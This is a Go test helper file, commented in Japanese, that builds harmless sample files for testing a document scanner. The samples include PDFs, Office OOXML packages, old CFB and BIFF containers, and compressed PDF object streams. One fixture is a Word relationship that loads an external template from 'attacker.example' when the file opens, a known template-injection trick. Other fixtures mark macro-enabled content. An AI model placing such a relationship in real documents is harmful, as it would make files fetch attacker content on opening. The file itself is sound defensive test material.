package filescan_test

import (
	"archive/zip"
	"bytes"
	"compress/zlib"
	"encoding/binary"
	"fmt"
	"testing"
	"unicode/utf16"
)

// 試験で使う、害の無い小さなファイルを組み立てる部品（本物のマルウェアは使わない）。

const (
	goodPDF = "%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n"

	typesDocx = `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">` +
		`<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>`
	typesXlsx = `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">` +
		`<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>`
	typesPptx = `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">` +
		`<Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/></Types>`
	typesMacroDocx = `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">` +
		`<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>`

	relsRoot = `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
		`<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`
	// ふつうのリンク（押したときだけ開く）は許す
	relsHyperlink = `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
		`<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/" TargetMode="External"/></Relationships>`
	// 開いたときに外のテンプレートを読み込む設定（Word の脆弱性で使われた手口）
	relsTemplate = `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">` +
		`<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://attacker.example/t.dotm" TargetMode="External"/></Relationships>`
)

type zipEnt struct {
	name   string
	body   []byte
	method uint16
	flags  uint16
}

// zipOf は、ZIP を組み立てる（method が 0 なら Deflate）。
func zipOf(t *testing.T, ents ...zipEnt) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, e := range ents {
		m := e.method
		if m == 0 {
			m = zip.Deflate
		}
		w, err := zw.CreateHeader(&zip.FileHeader{Name: e.name, Method: m, Flags: e.flags})
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(e.body); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// ooxml は、Office の新しい形式の小さなファイルを作る（名前 → 中身）。
func ooxml(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var ents []zipEnt
	for _, name := range []string{"[Content_Types].xml", "_rels/.rels", "word/document.xml", "word/_rels/document.xml.rels",
		"xl/workbook.xml", "ppt/presentation.xml", "word/vbaProject.bin", "word/embeddings/oleObject1.bin"} {
		if body, ok := files[name]; ok {
			ents = append(ents, zipEnt{name: name, body: []byte(body)})
		}
	}
	return zipOf(t, ents...)
}

func goodDocx(t *testing.T) []byte {
	return ooxml(t, map[string]string{"[Content_Types].xml": typesDocx, "_rels/.rels": relsRoot,
		"word/document.xml": "<w:document/>", "word/_rels/document.xml.rels": relsHyperlink})
}

// cfbEnt は、CFB（古い Office・パスワード付きの Office の入れ物）の中のストリーム・入れ物 1 つ。
type cfbEnt struct {
	name string
	typ  byte // 1 は入れ物、2 はストリーム
	data []byte
}

// buildCFB は、小さな CFB を組み立てる（区画 512 バイト。読むストリームは 4096 バイト以上にして、ふつうの区画に置く）。
func buildCFB(t *testing.T, ents []cfbEnt) []byte {
	t.Helper()
	const ss = 512
	le16 := func(b []byte, v uint16) { binary.LittleEndian.PutUint16(b, v) }
	le32 := func(b []byte, v uint32) { binary.LittleEndian.PutUint32(b, v) }
	dirSectors := ((len(ents)+1)*128 + ss - 1) / ss
	secs := make([]int, len(ents))
	total := 1 + dirSectors
	for i, e := range ents {
		if e.typ == 2 && len(e.data) > 0 {
			secs[i] = (len(e.data) + ss - 1) / ss
			total += secs[i]
		}
	}
	if total > 128 {
		t.Fatal("試験の CFB が大きすぎます")
	}
	fat := make([]uint32, 128)
	for i := range fat {
		fat[i] = 0xFFFFFFFF
	}
	fat[0] = 0xFFFFFFFD
	chain := func(start, n int) {
		for j := 0; j < n; j++ {
			if j == n-1 {
				fat[start+j] = 0xFFFFFFFE
			} else {
				fat[start+j] = uint32(start + j + 1)
			}
		}
	}
	chain(1, dirSectors)
	next := 1 + dirSectors
	starts := make([]uint32, len(ents))
	for i := range ents {
		if secs[i] == 0 {
			starts[i] = 0xFFFFFFFE
			continue
		}
		starts[i] = uint32(next)
		chain(next, secs[i])
		next += secs[i]
	}
	hdr := make([]byte, ss)
	copy(hdr, []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1})
	le16(hdr[24:], 0x3E)
	le16(hdr[26:], 3)
	le16(hdr[28:], 0xFFFE)
	le16(hdr[30:], 9)
	le16(hdr[32:], 6)
	le32(hdr[44:], 1)
	le32(hdr[48:], 1)
	le32(hdr[56:], 4096)
	le32(hdr[60:], 0xFFFFFFFE)
	le32(hdr[68:], 0xFFFFFFFE)
	le32(hdr[76:], 0)
	for i := 1; i < 109; i++ {
		le32(hdr[76+4*i:], 0xFFFFFFFF)
	}
	out := append([]byte{}, hdr...)
	fatSec := make([]byte, ss)
	for i, v := range fat {
		le32(fatSec[4*i:], v)
	}
	out = append(out, fatSec...)
	dir := make([]byte, dirSectors*ss)
	entry := func(i int, name string, typ byte, start uint32, size uint64) {
		b := dir[i*128 : (i+1)*128]
		u := utf16.Encode([]rune(name))
		for j, c := range u {
			le16(b[2*j:], c)
		}
		le16(b[64:], uint16(2*(len(u)+1)))
		b[66], b[67] = typ, 1
		le32(b[68:], 0xFFFFFFFF)
		le32(b[72:], 0xFFFFFFFF)
		le32(b[76:], 0xFFFFFFFF)
		le32(b[116:], start)
		binary.LittleEndian.PutUint64(b[120:], size)
	}
	entry(0, "Root Entry", 5, 0xFFFFFFFE, 0)
	for i, e := range ents {
		entry(i+1, e.name, e.typ, starts[i], uint64(len(e.data)))
	}
	out = append(out, dir...)
	for i, e := range ents {
		if secs[i] > 0 {
			d := make([]byte, secs[i]*ss)
			copy(d, e.data)
			out = append(out, d...)
		}
	}
	return out
}

// biff は、Excel の古い形式の本体（BIFF のレコードの並び。4096 バイトまで 0 で埋める）を作る。sheetType は 0（ふつうのシート）か 1（マクロのシート）。
func biff(sheetType byte) []byte {
	rec := func(typ uint16, body []byte) []byte {
		b := make([]byte, 4+len(body))
		binary.LittleEndian.PutUint16(b, typ)
		binary.LittleEndian.PutUint16(b[2:], uint16(len(body)))
		copy(b[4:], body)
		return b
	}
	var out []byte
	out = append(out, rec(0x0809, make([]byte, 16))...)
	out = append(out, rec(0x0085, []byte{0, 0, 0, 0, 0, sheetType, 1, 0, 'S'})...)
	out = append(out, rec(0x000A, nil)...)
	return append(out, make([]byte, 4096)...)
}

// pdfWithObjStm は、圧縮された入れ物（ObjStm）の中に inner を入れた PDF を作る。
func pdfWithObjStm(t *testing.T, inner string) []byte {
	t.Helper()
	var comp bytes.Buffer
	zw := zlib.NewWriter(&comp)
	if _, err := zw.Write([]byte(inner)); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	var b bytes.Buffer
	fmt.Fprintf(&b, "%%PDF-1.7\n5 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length %d >>\nstream\n", comp.Len())
	b.Write(comp.Bytes())
	b.WriteString("\nendstream\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n")
	return b.Bytes()
}
